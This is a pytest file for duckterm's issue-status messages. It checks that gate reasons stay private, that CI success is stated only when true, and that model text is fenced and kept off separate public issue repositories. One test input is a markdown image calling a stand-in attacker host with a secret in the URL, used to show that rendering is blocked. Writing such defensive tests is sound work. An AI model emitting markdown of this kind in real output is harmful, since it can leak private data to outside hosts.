"""What a run posts on its issue: nothing from the gates' reasons, and model
text only where it is the point, fenced so it can't link, embed or mention."""

from typing import Any

import pytest

from duckterm.autopilot import issue_status

META: dict[str, Any] = {"id": "r1", "repo": "o/code", "pr": {"number": 5}}
WHY = "path rule (security): src/secret_store.py; could break billing in o/code"


def test_gate_comments_never_carry_the_gates_reasons() -> None:
    spec = issue_status.message(META, "spec-gate", WHY) or ""
    merge = issue_status.message({**META, "merge_gate": {"why": WHY}}, "merge-gate") or ""
    for body in (spec, merge):
        assert "secret_store" not in body and "billing" not in body
        assert "Approvals are given in DuckTerm" in body


@pytest.mark.parametrize(("ci", "said"), [("pass", True), ("none", False), (None, False)])
def test_a_merge_comment_says_ci_passed_only_when_it_did(ci: str | None, said: bool) -> None:
    body = issue_status.message({**META, "ci": ci}, "merge-gate") or ""
    assert ("passed CI" in body) is said


@pytest.mark.parametrize(("kind", "cap"), [("needs_info", 3000), ("declined", 500)])
def test_model_text_is_fenced_so_links_images_and_mentions_do_not_render(
    kind: str, cap: int
) -> None:
    text = "Ping @org/team ![x](https://evil.example/?d=secret) ``` closed?\n" + "y" * cap
    body = issue_status.message(META, kind, text) or ""
    fence = "````"  # longer than the longest backtick run in the text
    assert f"{fence}text\n" in body and body.count(fence) == 2
    inside = body.split(f"{fence}text\n", 1)[1].split(f"\n{fence}", 1)[0]
    assert inside.startswith("Ping @org/team ![x]") and len(inside) <= cap


@pytest.mark.parametrize("kind", ["needs_info", "declined"])
def test_model_text_stays_off_an_issue_repository_apart_from_the_code(kind: str) -> None:
    # issues in a separate (maybe public) repository never see text the
    # model wrote from private code
    body = issue_status.message({**META, "issue_repo": "o/reports"}, kind, "uses src/x.py") or ""
    assert "src/x.py" not in body and "```" not in body


@pytest.mark.parametrize("kind", ["pr", "merged", "merge-gate", "ended"])
def test_a_separate_issue_repository_is_never_told_the_code_repository(kind: str) -> None:
    body = issue_status.message({**META, "issue_repo": "o/reports"}, kind) or ""
    assert "o/code" not in body and "the pull request" in body.lower()
    own = issue_status.message(META, kind) or ""
    assert "o/code#5" in own
